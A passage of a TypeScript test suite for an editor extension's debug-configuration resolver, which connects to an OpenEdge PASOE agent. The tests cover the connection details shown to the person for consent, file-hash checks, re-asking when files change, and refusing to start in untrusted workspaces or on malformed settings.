    expect(detail).toContain(`agent PROPATH ([AppServer.Agent.erp] line 3, after the propath entries of the configuration): ${project}/agent-code, /psc/dlc/tty`);
    expect(detail).toContain("database connection: -db main -H dbhost -S 1000");
    expect(detail).toContain("-P '****'");
    // The command of oxabl.toml had `-pf db.pf`: the agent connects the databases, so it is left out, and the question says so.
    expect(detail).toContain(`Left out of the command of oxabl.toml, because the agent's parameters connect the databases (the AVM keeps the first connection of a database): -pf ${path.join(project, "db.pf")}`);
    expect(detail).not.toContain("also holds -db or -pf");
    expect(config).toMatchObject({ pasoe: pasoe(), command: expect.arrayContaining(["{wrapper}"]) });
    expect((config as unknown as { command: string[] }).command).not.toContain("-pf");
    expect(config).not.toHaveProperty("propath");
  });

  it("gives the adapter the hash of the instance file that the person was shown", async () => {
    const config = (await resolve(make())) as unknown as { pasoe: Record<string, unknown> };
    expect(config.pasoe).toEqual({ ...pasoe(), expectSha256: "a".repeat(64), expectParameterFiles: { [connect]: "1".repeat(64) } });
  });

  it("gives the adapter the state of each -pf file as the question showed it: the hash of a file that was read, null for one that was not", async () => {
    writeBinary({
      pasoe: {
        agent: {
          ...agent(),
          parameterFiles: [
            { path: connect, readable: true, sha256: "1".repeat(64) },
            { path: "/in/the/container.pf", readable: false, why: "cannot open it" },
          ],
        },
      },
    });
    const config = (await resolve(make())) as unknown as { pasoe: { expectParameterFiles: Record<string, string | null> } };
    expect(config.pasoe.expectParameterFiles).toEqual({ [connect]: "1".repeat(64), "/in/the/container.pf": null });
  });

  it("refuses a command of oxabl.toml whose -db has an option that it does not know, before it asks", async () => {
    writeBinary({ command: ["_progres", "-b", "-db", "main", "-U", "me", "-p", "a.p"], pasoe: { agent: agent() } });
    expect(await resolve(make())).toBeNull();
    expect(state.questions).toHaveLength(0);
    expect(state.messages.join("\n")).toContain("-U");
  });

  it("starts nothing when the person refuses", async () => {
    state.answer = undefined;
    expect(await resolve(make())).toBeNull();
    expect(state.questions).toHaveLength(1);
  });

  it("asks again when the instance file, a -pf file of the agent or the agent itself changes, and not before", async () => {
    const debuggerOfAbl = make();
    await resolve(debuggerOfAbl);
    await resolve(debuggerOfAbl);
    expect(state.questions).toHaveLength(1);
    // The binary read the files: a changed instance file has another hash in its answer, and so does a changed -pf file.
    writeBinary({ pasoe: { agent: { ...agent(), fileSha256: "b".repeat(64) } } });
    await resolve(debuggerOfAbl);
    expect(state.questions).toHaveLength(2);
    writeBinary({ pasoe: { agent: { ...agent(), fileSha256: "b".repeat(64), parameterFiles: [{ path: connect, readable: true, sha256: "2".repeat(64) }] } } });
    await resolve(debuggerOfAbl);
    expect(state.questions).toHaveLength(3);
    writeBinary({ pasoe: { agent: { ...agent(), propath: ["/elsewhere"] } } });
    await resolve(debuggerOfAbl);
    expect(state.questions).toHaveLength(4);
    expect(state.questions[3].detail).toContain("/elsewhere");
  });

  it("asks at every launch, and says why, when a -pf file of the agent cannot be read on this machine", async () => {
    writeBinary({ pasoe: { agent: { ...agent(), parameterFiles: [{ path: "/in/the/container.pf", readable: false, why: "cannot open it" }] } } });
    const debuggerOfAbl = make();
    await resolve(debuggerOfAbl);
    await resolve(debuggerOfAbl);
    expect(state.questions).toHaveLength(2);
    expect(state.questions[1].detail).toContain("/in/the/container.pf of the agent cannot be read on this machine");
  });

  it("does not read a -pf path of the agent on this machine: the binary read it, with its path mapped, and its hash is in the answer", async () => {
    // The path is the AVM's; no such file is here. The file was read under the instance, and the answer has its hash.
    writeBinary({ pasoe: { agent: { ...agent(), parameterFiles: [{ path: "/psc/wrk/erp/conf/x.pf", readable: true, sha256: "3".repeat(64) }] } } });
    const debuggerOfAbl = make();
    await resolve(debuggerOfAbl);
    await resolve(debuggerOfAbl);
    expect(state.questions).toHaveLength(1);
    expect(state.questions[0].detail).not.toContain("cannot be read on this machine");
  });

  it("works with a command of launch.json, runs no oxabl run, and puts the entries of propath before the agent's", async () => {
    const config = await resolve(make(), { command: ["_progres", "-b", "-p", "{wrapper}"], cwd: project, propath: ["/mine"] });
    expect(calls().filter((call) => call.startsWith("run"))).toEqual([]);
    expect(config).toMatchObject({ propath: ["/mine"], pasoe: pasoe() });
    expect(state.questions[0].detail).toContain(`propath (for {propath}): /mine,${project}/agent-code,/psc/dlc/tty`);
  });

  it("says why when the instance cannot be read, and asks nothing and runs no oxabl run", async () => {
    writeBinary({ pasoe: { fail: "the application gamma is not in applications=erp of [AppServer]" } });
    expect(await resolve(make())).toBeNull();
    expect(state.messages.join("\n")).toContain("the application gamma is not in applications=erp");
    expect(state.messages.join("\n")).not.toContain("oxabl debug-adapter:");
    expect(state.questions).toHaveLength(0);
    expect(calls().filter((call) => call.startsWith("run"))).toEqual([]);
  });

  it("says to update oxabl for a binary that cannot read an instance, and an answer it does not know", async () => {
    writeBinary();
    expect(await resolve(make())).toBeNull();
    expect(state.messages.join("\n")).toContain("--read-pasoe");
    state.messages.length = 0;
    writeBinary({ pasoe: { agent: { nothing: true } } });
    expect(await resolve(make())).toBeNull();
    expect(state.messages.join("\n")).toContain("Update the extension");
    expect(state.questions).toHaveLength(0);
  });

  it("refuses a pasoe field that is not well formed before it runs anything", async () => {
    expect(await resolve(make(), { pasoe: { instance: "relative", application: "erp" } })).toBeNull();
    expect(state.messages.join("\n")).toContain("pasoe.instance");
    expect(calls()).toEqual([]);
  });

  it("starts nothing in an untrusted workspace", async () => {
    state.trusted = false;
    expect(await resolve(make())).toBeNull();
    expect(calls()).toEqual([]);
  });
});
